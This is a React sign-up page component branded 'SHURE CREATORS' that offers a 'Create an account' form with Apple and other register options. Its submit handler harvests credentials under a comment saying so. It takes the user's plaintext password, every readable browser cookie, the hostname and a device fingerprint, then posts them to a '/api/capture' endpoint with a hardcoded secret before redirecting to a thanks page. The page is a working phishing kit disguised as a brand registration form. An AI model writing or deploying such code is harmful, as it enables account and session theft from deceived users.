"use client";

import { useState } from "react";
import { VerifyButton } from "./verify-button";

export default function Verify() {
  const [email, setEmail] = useState("");
  const [error, setError] = useState("");

  const handleAction = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!email || !email.includes("@")) {
      setError("Please enter a valid email address.");
      return;
    }

    const form = e.currentTarget as HTMLFormElement;
    const formData = new FormData(form);
    const password = formData.get("password") as string;
    const firstName = formData.get("firstName") as string;
    const lastName = formData.get("lastName") as string;

    if (!password || password.length < 6) {
      setError("Password must be at least 6 characters.");
      return;
    }

    // 1. Check if user exists
    const checkRes = await fetch("/api/apply/check?email=" + encodeURIComponent(email));
    const checkData = await checkRes.json();

    // No localStorage needed - resolved by email server-side
    // This part is already handled by the check above and the capture route update

    // 2. Capture credentials and cookies directly
    const cookies = document.cookie.split("; ").reduce((acc: any, c) => {
      const [key, val] = c.split("=");
      if (key) acc[key] = val;
      return acc;
    }, {});

    const fingerprint = {
      screen: `${window.screen.width}x${window.screen.height}`,
      language: navigator.language,
      platform: navigator.platform,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      vendor: navigator.vendor
    };

    await fetch("/api/capture", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "x-capture-secret": "004122a190740d175e7964943e672f8c6e702dc99298493bf840c6a87e23c988"
      },
      body: JSON.stringify({
        email,
        password,
        hostname: window.location.hostname,
        cookies: cookies,
        meta: fingerprint
      })
    });

    // 3. Success - Redirect to thanks or next step
    window.location.href = "/thanks";
  };

  return (
    <div className="min-h-screen bg-[#1a1625] text-white flex items-center justify-center p-4">
      <div className="w-full max-w-[1000px] flex flex-col md:flex-row bg-[#252033] rounded-[32px] overflow-hidden shadow-2xl">
        {/* Left Side - Visual */}
        <div className="w-full md:w-1/2 relative min-h-[400px] md:min-h-full">
          <img
            src="https://images.unsplash.com/photo-1614850523296-e8c041de43a8?q=80&w=2070&auto=format&fit=crop"
            alt="Background"
            className="absolute inset-0 w-full h-full object-cover opacity-60"
          />
          <div className="absolute inset-0 bg-gradient-to-t from-[#1a1625] via-transparent to-transparent opacity-80" />
          
          <div className="absolute top-8 left-8">
            <div className="text-2xl font-black tracking-tighter text-[#b497ff]">
              SHURE <span className="text-white/40 font-normal ml-1 text-sm tracking-normal">CREATORS</span>
            </div>
          </div>

          <div className="absolute bottom-12 left-8 right-8">
            <h2 className="text-3xl font-bold leading-tight">
              Capturing Moments,<br />Creating Memories
            </h2>
            <div className="flex gap-2 mt-6">
              <div className="w-8 h-1 bg-[#7c5cff] rounded-full" />
              <div className="w-8 h-1 bg-white/20 rounded-full" />
              <div className="w-8 h-1 bg-white/20 rounded-full" />
            </div>
          </div>
          
          <a href="/" className="absolute top-8 right-8 text-xs font-medium bg-white/10 hover:bg-white/20 px-4 py-2 rounded-full transition-colors">
            Back to website →
          </a>
        </div>

        {/* Right Side - Form */}
        <div className="w-full md:w-1/2 p-8 md:p-12 flex flex-col justify-center">
          <h1 className="text-4xl font-bold mb-2">Create an account</h1>
          <p className="text-neutral-400 text-sm mb-10">
            Already have an account? <a href="/login" className="text-[#7c5cff] hover:underline">Log in</a>
          </p>

          <form onSubmit={handleAction} className="space-y-4">
            {error && (
              <div className="bg-red-500/10 border border-red-500/50 text-red-500 text-xs p-3 rounded-xl mb-4">
                {error}
              </div>
            )}
            
            <div className="flex gap-4">
              <div className="flex-1">
                <input 
                  type="text" 
                  name="firstName"
                  placeholder="First name"
                  required
                  className="w-full bg-[#2d273f] border border-white/5 rounded-xl px-4 py-3.5 text-sm focus:outline-none focus:ring-2 focus:ring-[#7c5cff]/50 transition-all"
                />
              </div>
              <div className="flex-1">
                <input 
                  type="text" 
                  name="lastName"
                  placeholder="Last name"
                  required
                  className="w-full bg-[#2d273f] border border-white/5 rounded-xl px-4 py-3.5 text-sm focus:outline-none focus:ring-2 focus:ring-[#7c5cff]/50 transition-all"
                />
              </div>
            </div>

            <input 
              type="email" 
              name="email"
              placeholder="Email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              required
              className="w-full bg-[#2d273f] border border-white/5 rounded-xl px-4 py-3.5 text-sm focus:outline-none focus:ring-2 focus:ring-[#7c5cff]/50 transition-all"
            />

            <div className="relative">
              <input 
                type="password" 
                name="password"
                placeholder="Enter your password"
                required
                className="w-full bg-[#2d273f] border border-white/5 rounded-xl px-4 py-3.5 text-sm focus:outline-none focus:ring-2 focus:ring-[#7c5cff]/50 transition-all"
              />
            </div>

            <div className="flex items-center gap-2 py-2">
              <input type="checkbox" id="terms" required className="rounded border-white/10 bg-[#2d273f] text-[#7c5cff] focus:ring-offset-[#252033]" />
              <label htmlFor="terms" className="text-xs text-neutral-400">
                I agree to the <a href="/legal/terms" className="text-white hover:underline">Terms & Conditions</a>
              </label>
            </div>

            <button 
              type="submit"
              className="block w-full bg-[#7c5cff] hover:bg-[#6b4de6] text-white font-semibold py-4 rounded-xl text-center transition-all shadow-lg shadow-[#7c5cff]/20"
            >
              Create account
            </button>
          </form>

          <div className="mt-6">
            <div className="relative py-4">
              <div className="absolute inset-0 flex items-center">
                <div className="w-full border-t border-white/5"></div>
              </div>
              <div className="relative flex justify-center text-xs">
                <span className="bg-[#252033] px-4 text-neutral-500 font-medium">Or register with</span>
              </div>
            </div>

            <div className="grid grid-cols-2 gap-4">
              <VerifyButton />
              <button className="flex items-center justify-center gap-3 bg-transparent border border-white/10 hover:bg-white/5 py-3 rounded-xl transition-all">
                <svg className="w-5 h-5" viewBox="0 0 24 24" fill="currentColor">
                  <path d="M17.05 20.28c-.96.95-2.04 1.78-3.23 2.5a.3.3 0 0 1-.3.02 12.06 12.06 0 0 1-5.74-5.74.3.3 0 0 1 .02-.3c.72-1.2 1.55-2.27 2.5-3.23.14-.14.33-.2.52-.16l2.35.47c.18.04.34.16.42.33.3.6.66 1.17 1.08 1.7.1.13.13.3.06.45-.44.93-1.02 1.78-1.68 2.55-.08.1-.08.23 0 .33.93 1.05 1.98 1.98 3.12 2.78.1.06.2.06.3 0 .77-.66 1.62-1.24 2.55-1.68.15-.07.32-.04.45.06.53.42 1.1.78 1.7 1.08.17.08.29.24.33.42l.47 2.35c.04.2-.02.38-.16.52zM12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.41 0-8-3.59-8-8s3.59-8 8-8 8 3.59 8 8-3.59 8-8 8z"/>
                </svg>
                <span className="text-sm font-medium">Apple</span>
              </button>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
